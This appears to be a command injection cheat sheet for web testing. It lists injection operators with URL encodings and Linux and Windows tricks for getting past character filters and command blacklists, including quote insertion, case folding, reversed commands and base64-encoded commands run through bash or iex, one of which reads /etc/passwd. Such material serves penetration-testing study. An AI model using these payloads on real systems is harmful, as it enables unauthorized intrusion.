---
title: 'Command Injection Cheatsheet'
description: 'Injection operators and filter/blacklist bypass techniques for Linux and Windows'
category: 'Web'
pubDate: '2026-12-29'
---

## Injection Operators

| Injection Operator | Injection Character | URL-Encoded Character | Executed Command |
|---|---|---|---|
| Semicolon | `;` | `%3b` | Both |
| New Line | `\n` | `%0a` | Both |
| Background | `&` | `%26` | Both (second output generally shown first) |
| Pipe | `\|` | `%7c` | Both (only second output is shown) |
| AND | `&&` | `%26%26` | Both (only if first succeeds) |
| OR | `\|\|` | `%7c%7c` | Second (only if first fails) |
| Sub-Shell | `` `` `` | `%60%60` | Both (Linux-only) |
| Sub-Shell | `$()` | `%24%28%29` | Both (Linux-only) |

---

## Linux

### Filtered Character Bypass

| Code | Description |
|---|---|
| `printenv` | View all environment variables |
| **Spaces** | |
| `%09` | Tab instead of a space |
| `${IFS}` | Replaced with a space and a tab; cannot be used inside a sub-shell (`$()`) |
| `{ls,-la}` | Commas are replaced with spaces |
| **Other Characters** | |
| `${PATH:0:1}` | Replaced with `/` |
| `${LS_COLORS:10:1}` | Replaced with `;` |
| `$(tr '!-}' '"-~'<<<[)` | Shift a character by one (`[` → `\`) |

### Blacklisted Command Bypass

| Code | Description |
|---|---|
| **Character Insertion** | |
| `'` or `"` | Total count must be even |
| `$@` or `\` | Linux only |
| **Case Manipulation** | |
| `$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")` | Execute a command regardless of case |
| `$(a="WhOaMi";printf %s "${a,,}")` | Another case-folding variation |
| **Reversed Commands** | |
| `echo 'whoami' \| rev` | Reverse a string |
| `$(rev<<<'imaohw')` | Execute a reversed command |
| **Encoded Commands** | |
| `echo -n 'cat /etc/passwd \| grep 33' \| base64` | Base64-encode a string |
| `bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)` | Execute a base64-encoded string |

---

## Windows

### Filtered Character Bypass

| Code | Description |
|---|---|
| `Get-ChildItem Env:` | View all environment variables (PowerShell) |
| **Spaces** | |
| `%09` | Tab instead of a space |
| `%PROGRAMFILES:~10,-5%` | Replaced with a space (CMD) |
| `$env:PROGRAMFILES[10]` | Replaced with a space (PowerShell) |
| **Other Characters** | |
| `%HOMEPATH:~0,-17%` | Replaced with `\` (CMD) |
| `$env:HOMEPATH[0]` | Replaced with `\` (PowerShell) |

### Blacklisted Command Bypass

| Code | Description |
|---|---|
| **Character Insertion** | |
| `'` or `"` | Total count must be even |
| `^` | Windows only (CMD) |
| **Case Manipulation** | |
| `WhoAmi` | Send the command with odd casing |
| **Reversed Commands** | |
| `"whoami"[-1..-20] -join ''` | Reverse a string |
| `iex "$('imaohw'[-1..-20] -join '')"` | Execute a reversed command |
| **Encoded Commands** | |
| `[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))` | Base64-encode a string |
| `iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"` | Execute a base64-encoded string |
